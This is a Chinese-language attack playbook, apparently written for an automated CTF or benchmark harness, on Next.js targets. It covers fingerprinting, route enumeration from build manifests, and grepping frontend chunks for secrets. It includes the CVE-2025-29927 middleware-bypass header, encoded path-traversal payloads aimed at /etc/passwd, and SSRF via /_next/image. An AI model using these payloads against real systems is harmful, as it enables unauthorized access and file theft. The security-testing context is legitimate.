---
source: "harness 自建（XBOW 071/084 实测为 Next.js，/api/s3 路径穿越未成；技巧表按公开资料整理）"
version: "1.0"
category: web
---

# Next.js 目标：识别、路由枚举与路径穿越

检索词：next.js nextjs _next static __NEXT_DATA__ buildManifest 中间件 绕过 x-middleware-subrequest CVE-2025-29927 路径穿越 API route .rsc

## 识别（一次请求就能确认）

响应头 `x-powered-by: Next.js`，或页面里有 `/_next/static/`、`__NEXT_DATA__`、`/_next/image?url=`。

## 先枚举路由（最便宜的一步）

1. 从页面里拿 **buildId**：`__NEXT_DATA__` 的 `buildId` 字段，或 `/_next/static/<buildId>/` 路径。
2. 拉这两个清单，**所有页面路由都在里面**：
   - `/_next/static/<buildId>/_buildManifest.js`
   - `/_next/static/<buildId>/_ssgManifest.js`
3. 拉 `/_next/static/chunks/*.js`（从页面 `<script src>` 里拿文件名），`grep` 这些关键词：
   `fetch(`、`/api/`、`NEXT_PUBLIC_`、`secret`、`token`、`key`、`http://`（内网地址）、`admin`。
   前端 chunk 里的密钥和内网地址是这一类题最常见的入口。

## 中间件鉴权绕过（CVE-2025-29927）

受影响版本：< 15.2.3 / 14.2.25 / 13.5.9。给**任何一个**被中间件保护的路径加这个头：

```
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
```

（中间件文件叫 `src/middleware.ts` 时用 `src/middleware:...` 重复同样的次数；重复 5 次是常见 PoC，
也可以试只写一次。）返回 200 且拿到本来要登录才给的内容 → 绕过成功。

**版本对不上就别试**：先从 `/_next/static/chunks/` 里找版本号（`next/dist` 的注释或 `__NEXT_DATA__`），
或者直接试一次（成本一次请求）。

## API route 路径穿越

Next 会规整 URL 里的 `../`，所以要靠编码：

```
/api/files/..%2f..%2f..%2fetc%2fpasswd
/api/files/%2e%2e%2f%2e%2e%2fetc%2fpasswd
/api/files/....//....//etc/passwd
/api/files/%252e%252e%252fetc%252fpasswd        # 双重编码
```

判据：响应体是文件内容（`root:x:0:0`）而不是 `{"error":...}` 或 404。
`404` 且响应是 Next 的错误页 → 路由不存在，去枚举出的路由里换一条（尤其是 `[...slug]` / `[file]` 这类动态段）。

相关端点也值得一试：`/_next/data/<buildId>/<route>.json`（SSR 页面 props）、
`<route>?_rsc=1` 与 `<route>.rsc`（RSC 载荷，有时绕过缓存/鉴权）。

## 其他高频点

- `/_next/image?url=`：SSRF。只有 `remotePatterns`/`domains` 配错时能打内网；先看 chunk 里的配置。
- `next.config.js` 的 `rewrites`/`redirects`：chunk 里能读到映射规则，有时把内部路径暴露出来。
- `output: 'standalone'` 的部署常带 `.next/server/` 路径泄露。

## 顺序建议

枚举清单 → chunk 里 grep 密钥/内网地址 → 试中间件绕过（一次请求）→ 试编码穿越（每个路由 3~4 个编码，最多两条路由）。
**每一步只试一次**，失败就换下一类，别在同一个 404 上反复换编码。
